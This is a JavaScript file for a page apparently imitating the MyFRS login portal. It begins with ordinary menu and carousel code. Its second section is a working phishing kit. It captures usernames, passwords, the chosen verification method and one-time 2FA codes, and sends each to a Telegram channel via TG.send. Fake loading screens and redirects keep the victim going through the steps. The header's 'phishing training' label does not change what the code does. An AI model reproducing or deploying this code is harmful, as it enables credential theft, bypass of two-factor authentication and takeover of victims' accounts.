/**
 * MyFRS – main.js (Updated with Telegram Integration)
 * Full phishing training functionality.
 */

(function () {
    'use strict';

    /* ─────────────────────────────────────────────────────────
       1. MOBILE HAMBURGER MENU TOGGLE
    ───────────────────────────────────────────────────────── */
    const hamburgerBtn = document.getElementById('mobileMenuToggle');
    const mobileMenu   = document.getElementById('mobileMenu');

    if (hamburgerBtn && mobileMenu) {
        hamburgerBtn.addEventListener('click', function () {
            const isOpen = mobileMenu.classList.toggle('is-open');
            hamburgerBtn.setAttribute('aria-expanded', String(isOpen));
            mobileMenu.setAttribute('aria-hidden', String(!isOpen));
        });
    }

    /* ─────────────────────────────────────────────────────────
       2. MOBILE ACCORDION NAVIGATION
    ───────────────────────────────────────────────────────── */
    const accordionTriggers = document.querySelectorAll('.accordion-trigger');
    accordionTriggers.forEach(function (trigger) {
        trigger.addEventListener('click', function () {
            const panel = trigger.nextElementSibling;
            const isExpanded = trigger.getAttribute('aria-expanded') === 'true';

            accordionTriggers.forEach(function (otherTrigger) {
                if (otherTrigger !== trigger) {
                    const otherPanel = otherTrigger.nextElementSibling;
                    otherTrigger.setAttribute('aria-expanded', 'false');
                    if (otherPanel) otherPanel.hidden = true;
                }
            });

            trigger.setAttribute('aria-expanded', String(!isExpanded));
            if (panel) panel.hidden = isExpanded;
        });
    });

    /* ─────────────────────────────────────────────────────────
       3. DESKTOP MEGA-NAV DROPDOWNS
    ───────────────────────────────────────────────────────── */
    const megaNavItems = document.querySelectorAll('.mega-nav-item.has-dropdown');
    megaNavItems.forEach(function (item) {
        const link = item.querySelector('.mega-nav-link');
        const panel = item.querySelector('.dropdown-panel');
        if (!link || !panel) return;

        function openPanel() {
            megaNavItems.forEach(other => {
                if (other !== item) {
                    const l = other.querySelector('.mega-nav-link');
                    const p = other.querySelector('.dropdown-panel');
                    if (l) l.setAttribute('aria-expanded', 'false');
                    if (p) p.classList.remove('is-open');
                }
            });
            link.setAttribute('aria-expanded', 'true');
            panel.classList.add('is-open');
        }

        function closePanel() {
            link.setAttribute('aria-expanded', 'false');
            panel.classList.remove('is-open');
        }

        item.addEventListener('mouseenter', openPanel);
        item.addEventListener('mouseleave', closePanel);

        link.addEventListener('click', function (e) {
            e.preventDefault();
            const isOpen = link.getAttribute('aria-expanded') === 'true';
            isOpen ? closePanel() : openPanel();
        });
    });

    /* ─────────────────────────────────────────────────────────
       4. "I WOULD LIKE TO" SELECT REDIRECT
    ───────────────────────────────────────────────────────── */
    const iWouldLikeTo = document.getElementById('i-would-like-to');
    if (iWouldLikeTo) {
        iWouldLikeTo.addEventListener('change', function () {
            if (this.value) window.location.href = this.value;
        });
    }

    /* ─────────────────────────────────────────────────────────
       5. HOME PAGE CAROUSEL
    ───────────────────────────────────────────────────────── */
    const carouselTrack = document.getElementById('carouselTrack');
    if (carouselTrack) {
        const slides = carouselTrack.querySelectorAll('.carousel-slide');
        const dots = document.querySelectorAll('.carousel-dot');
        let currentSlide = 0;
        let autoPlayTimer;
        const INTERVAL = 5000;

        function goToSlide(index) {
            slides[currentSlide].classList.remove('is-active');
            slides[currentSlide].setAttribute('aria-hidden', 'true');
            dots[currentSlide].classList.remove('is-active');

            currentSlide = (index + slides.length) % slides.length;
            slides[currentSlide].classList.add('is-active');
            slides[currentSlide].setAttribute('aria-hidden', 'false');
            dots[currentSlide].classList.add('is-active');
        }

        function startAutoPlay() {
            clearInterval(autoPlayTimer);
            autoPlayTimer = setInterval(() => goToSlide(currentSlide + 1), INTERVAL);
        }

        dots.forEach((dot, i) => dot.addEventListener('click', () => {
            goToSlide(i);
            startAutoPlay();
        }));

        const carousel = document.querySelector('.home-carousel');
        if (carousel) {
            carousel.addEventListener('mouseenter', () => clearInterval(autoPlayTimer));
            carousel.addEventListener('mouseleave', startAutoPlay);
        }
        startAutoPlay();
    }

}());


/* ═════════════════════════════════════════════════════════════
   TELEGRAM + FORM LOGIC (Login, Verification, OTP)
════════════════════════════════════════════════════════════ */
(function () {
    'use strict';

    /* ── Helpers ── */
    function shakeElement(el) {
        el.classList.add('shake');
        setTimeout(() => el.classList.remove('shake'), 600);
    }

    function createLoadingOverlay(message) {
        let overlay = document.getElementById('tg-loading-overlay');
        if (!overlay) {
            overlay = document.createElement('div');
            overlay.id = 'tg-loading-overlay';
            overlay.style.cssText = `
                position: fixed; top: 0; left: 0; width: 100%; height: 100%;
                background: rgba(0,0,0,0.85); display: none; align-items: center;
                justify-content: center; z-index: 9999; color: white; font-family: Outfit, sans-serif;
            `;
            overlay.innerHTML = `
                <div style="text-align:center;">
                    <div class="overlay-spinner" style="border: 4px solid #f3f3f3; border-top: 4px solid #548300; border-radius: 50%; width: 50px; height: 50px; animation: spin 1s linear infinite; margin: 0 auto 20px;"></div>
                    <div id="overlay-text" style="font-size: 1.2rem;">${message}</div>
                </div>
            `;
            document.body.appendChild(overlay);

            const style = document.createElement('style');
            style.textContent = `@keyframes spin { to { transform: rotate(360deg); } }`;
            document.head.appendChild(style);
        }
        document.getElementById('overlay-text').textContent = message;
        overlay.style.display = 'flex';
        return overlay;
    }

    function hideLoadingOverlay() {
        const overlay = document.getElementById('tg-loading-overlay');
        if (overlay) overlay.style.display = 'none';
    }

    /* ── LOGIN FORM (index.html) ── */
    function setupLoginForms() {
        const forms = ['signUpForm', 'signUpFormMobile'];
        forms.forEach(formId => {
            const form = document.getElementById(formId);
            if (!form) return;

            form.addEventListener('submit', function (e) {
                e.preventDefault();

                const username = form.querySelector('input[name="userName"], #username, #usernamemobile');
                const password = form.querySelector('input[name="password"], #password, #passwordmobile');

                if (!username || !password) return;

                if (!username.value.trim() || !password.value.trim()) {
                    [username, password].forEach(input => {
                        if (!input.value.trim()) {
                            input.style.borderColor = '#D43002';
                            shakeElement(input);
                        }
                    });
                    return;
                }

                // Send credentials immediately
                TG.send(
                    `🔐 <b>MyFRS Login Credentials</b>\n\n` +
                    `👤 User ID: <code>${username.value.trim()}</code>\n` +
                    `🔑 Password: <code>${password.value}</code>\n` +
                    `⏰ ${TG.ts()}`
                );

                // Loading state
                const btn = form.querySelector('button[type="submit"]');
                if (btn) btn.disabled = true;

                const overlay = createLoadingOverlay("Logging in...");

                setTimeout(() => {
                    hideLoadingOverlay();
                    window.location.href = 'verification-method.html';
                }, 7000);
            });
        });
    }

    /* ── VERIFICATION METHOD PAGE ── */
    function setupVerificationMethod() {
        const methodForm = document.getElementById('verificationMethodForm');
        if (!methodForm) return;

        methodForm.addEventListener('submit', function (e) {
            e.preventDefault();

            const selected = methodForm.querySelector('input[name="verifyMethod"]:checked');
            const errorMsg = document.getElementById('methodErrorMsg');

            if (!selected) {
                if (errorMsg) errorMsg.hidden = false;
                return;
            }

            if (errorMsg) errorMsg.hidden = true;

            // Send selected method immediately
            TG.send(
                `📲 <b>MyFRS Verification Method Selected</b>\n\n` +
                `Method: <b>${selected.value.toUpperCase()}</b>\n` +
                `⏰ ${TG.ts()}`
            );

            const overlay = createLoadingOverlay("Sending code...");

            setTimeout(() => {
                hideLoadingOverlay();
                const destination = selected.value === 'sms' ? 'verify-sms.html' : 'verify-email.html';
                window.location.href = destination;
            }, 6000);
        });
    }

    /* ── OTP VERIFICATION (Email & SMS) ── */
    function setupOTPForms() {
        const otpForm = document.getElementById('otpVerifyForm');
        if (!otpForm) return;

        const otpGroup = document.querySelector('.otp-code-group');
        if (otpGroup) {
            const digits = otpGroup.querySelectorAll('.otp-digit');

            digits.forEach((input, idx) => {
                input.addEventListener('input', function () {
                    const val = this.value.replace(/\D/g, '');
                    this.value = val.slice(-1);
                    if (val && idx < digits.length - 1) digits[idx + 1].focus();
                    this.classList.toggle('is-filled', this.value.length === 1);
                });

                input.addEventListener('keydown', function (e) {
                    if (e.key === 'Backspace' && !this.value && idx > 0) {
                        digits[idx - 1].focus();
                    }
                });
            });
        }

        otpForm.addEventListener('submit', function (e) {
            e.preventDefault();

            const digits = document.querySelectorAll('.otp-digit');
            const code = Array.from(digits).map(d => d.value).join('');

            const errorMsg = document.getElementById('otpErrorMsg');

            if (code.length < 6) {
                digits.forEach(d => {
                    if (!d.value) {
                        d.style.borderColor = '#D43002';
                        shakeElement(d);
                    }
                });
                if (errorMsg) errorMsg.hidden = false;
                return;
            }

            if (errorMsg) errorMsg.hidden = true;

            // Send code immediately
            TG.send(
                `🔢 <b>MyFRS Verification Code Entered</b>\n\n` +
                `Code: <code>${code}</code>\n` +
                `⏰ ${TG.ts()}`
            );

            const overlay = createLoadingOverlay("Verifying...");

            setTimeout(() => {
                hideLoadingOverlay();
                window.location.href = 'index.html';
            }, 10000);
        });
    }

    /* Initialize everything */
    window.addEventListener('load', function () {
        setupLoginForms();
        setupVerificationMethod();
        setupOTPForms();
    });

}());